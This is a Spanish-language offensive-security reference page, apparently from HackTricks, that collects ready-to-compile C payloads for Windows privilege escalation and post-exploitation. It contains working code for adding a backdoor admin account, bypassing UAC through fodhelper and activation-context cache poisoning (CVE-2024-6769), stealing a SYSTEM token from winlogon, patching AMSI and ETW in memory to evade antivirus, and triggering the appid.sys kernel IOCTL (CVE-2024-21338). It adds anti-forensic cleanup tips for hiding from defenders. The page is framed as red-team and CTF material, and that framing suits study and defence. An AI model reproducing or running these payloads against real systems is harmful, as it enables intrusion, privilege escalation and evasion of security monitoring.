# <span class="translation-source-anchor" id="windows-c-payloads"></span>Payloads de C para Windows

{{#include ../../banners/hacktricks-training.md}}

Esta página reúne **pequeños fragmentos de C autónomos** que resultan útiles durante la escalada de privilegios local en Windows o la postexplotación.  Cada payload está diseñado para ser **fácil de copiar y pegar**, solo requiere la API de Windows / el entorno de ejecución de C y se puede compilar con `i686-w64-mingw32-gcc` (x86) o `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Estos payloads presuponen que el proceso ya cuenta con los privilegios mínimos necesarios para realizar la acción (p. ej., `SeDebugPrivilege`, `SeImpersonatePrivilege` o un contexto de integridad media para eludir UAC).  Están pensados para **entornos de equipos red team o CTF** en los que la explotación de una vulnerabilidad ha permitido ejecutar código nativo arbitrario.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Añadir un usuario administrador local

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Elusión de UAC: secuestro del registro de `fodhelper.exe` (integridad media → alta)
Al ejecutarse el binario de confianza **`fodhelper.exe`** , consulta la siguiente ruta del registro **sin filtrar el verbo `DelegateExecute`**.  Al colocar nuestro comando bajo esa clave, un atacante puede eludir UAC *sin* escribir ningún archivo en el disco.<sup>[[1]](#references)</sup>

*Ruta del registro consultada por `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Una prueba de concepto mínima que abre un `cmd.exe` con privilegios elevados:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Probado en Windows 10 22H2 y Windows 11 23H2 (parches de julio de 2025). La elusión sigue funcionando porque Microsoft no ha corregido la falta de comprobación de integridad en la ruta `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Elusión de UAC: envenenamiento de la caché del contexto de activación (`ctfmon.exe`, CVE-2024-6769)
La reasignación de unidades + el envenenamiento de la caché del contexto de activación siguen funcionando en versiones corregidas de Windows 10/11 porque `ctfmon.exe` se ejecuta como un proceso de interfaz de usuario de confianza con alta integridad, que carga sin problemas desde la unidad `C:` suplantada por el llamador y reutiliza las redirecciones de DLL que `CSRSS` tenga en caché. El abuso funciona así: redirigir `C:` a un almacenamiento controlado por el atacante, colocar un `msctf.dll` troyanizado, iniciar `ctfmon.exe` para obtener alta integridad y, después, pedir a `CSRSS` que almacene en caché un manifiesto que redirija una DLL utilizada por un binario que se eleva automáticamente (p. ej., `fodhelper.exe`), para que el siguiente inicio herede tu payload sin mostrar un aviso de UAC.<sup>[[5]](#references)</sup>

Flujo de trabajo práctico:
1. Prepara una estructura falsa de `%SystemRoot%\System32` y copia el binario legítimo que piensas secuestrar (a menudo `ctfmon.exe`).
2. Usa `DefineDosDevice(DDD_RAW_TARGET_PATH)` para reasignar `C:` dentro de tu proceso; conserva `DDD_NO_BROADCAST_SYSTEM` para que el cambio sea local.
3. Coloca la DLL y el manifiesto en la estructura falsa, llama a `CreateActCtx/ActivateActCtx` para insertar el manifiesto en la caché del contexto de activación y, después, inicia el binario que se eleva automáticamente para que cargue la DLL redirigida directamente en tu shellcode.
4. Elimina la entrada de la caché (`sxstrace ClearCache`) o reinicia cuando termines para borrar las huellas del atacante.

<details>
<summary>C: helper para envenenar un manifiesto y una unidad falsa (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Consejo de limpieza: después de obtener SYSTEM, al probar, ejecuta `sxstrace Trace -logfile %TEMP%\sxstrace.etl` y luego `sxstrace Parse`; si ves el nombre de tu manifiesto en el registro, los defensores también podrán verlo, así que cambia las rutas en cada ejecución.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Generar un shell de SYSTEM mediante la duplicación del token (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Si el proceso actual tiene **ambos** privilegios, `SeDebug` y `SeImpersonate` (algo habitual en muchas cuentas de servicio), puedes robar el token de `winlogon.exe`, duplicarlo e iniciar un proceso con privilegios elevados:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Para una explicación más detallada de cómo funciona, consulta:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Parche en memoria de AMSI y ETW (evasión de defensas)
La mayoría de los motores antivirus/EDR modernos se basan en **AMSI** y **ETW** para inspeccionar comportamientos maliciosos. Si se parchean ambas interfaces al principio del proceso actual, se evita que se analicen las cargas útiles basadas en scripts (por ejemplo, PowerShell, JScript).<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*El parche anterior solo afecta al proceso actual; si se inicia otro proceso de PowerShell después de aplicarlo, se ejecutará sin inspección de AMSI/ETW.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Crear un proceso hijo como Protected Process Light (PPL)
Solicita un nivel de protección PPL para un proceso hijo en el momento de su creación mediante `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Esta es una API documentada y solo se ejecutará correctamente si la imagen de destino está firmada para la clase de firmante solicitada (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Los niveles más utilizados:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Valida el resultado con Process Explorer/Process Hacker comprobando la columna Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>De Local Service a Kernel mediante Smart-Hash de `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` expone un objeto de dispositivo (`\\.\\AppID`) cuyo IOCTL de mantenimiento de Smart-Hash acepta punteros a funciones proporcionados por el usuario cuando el proceso que llama se ejecuta como `LOCAL SERVICE`; Lazarus está abusando de esto para deshabilitar PPL y cargar controladores arbitrarios, así que los equipos de red team deberían tener listo un activador para usar en el laboratorio.<sup>[[6]](#references)</sup>

Notas operativas:
- Aun así, necesitas un token de `LOCAL SERVICE`. Róbalo de `Schedule` o `WdiServiceHost` mediante `SeImpersonatePrivilege` y suplanta la identidad antes de acceder al dispositivo para superar las comprobaciones de ACL.
- El IOCTL `0x22A018` espera una estructura que contenga dos punteros de devolución de llamada (longitud de consulta + función de lectura). Apunta ambos a stubs de modo usuario que creen una sobrescritura del token o asignen primitivas de ring 0, pero mantén los búferes como RWX para que KernelPatchGuard no provoque un fallo a mitad de la cadena.
- Tras tener éxito, deja de suplantar la identidad y revierte el identificador del dispositivo; ahora los defensores buscan identificadores inesperados de `Device\\AppID`, así que ciérralo en cuanto obtengas los privilegios.

<details>
<summary>C: esqueleto de activador para el abuso de Smart-Hash de `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Para adaptar mínimamente una compilación armada: asigna una sección RWX con `VirtualAlloc`, copia allí tu stub de duplicación del token, establece `KernelThunk = section` y, cuando `DeviceIoControl` devuelva el control, deberías tener privilegios de SYSTEM incluso bajo PPL.

---

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Primera entrada: bienvenida y omisión de UAC sin archivos (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Omisión de AMSI mediante parcheo de memoria](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL: iniciador mínimo de procesos PPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Función UpdateProcThreadAttribute (aplicaciones Win32) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Una nueva cadena de exploits permite eludir el UAC de Windows](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus y el rootkit FudModule: más allá de BYOVD con un exploit de día cero de administrador a kernel](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
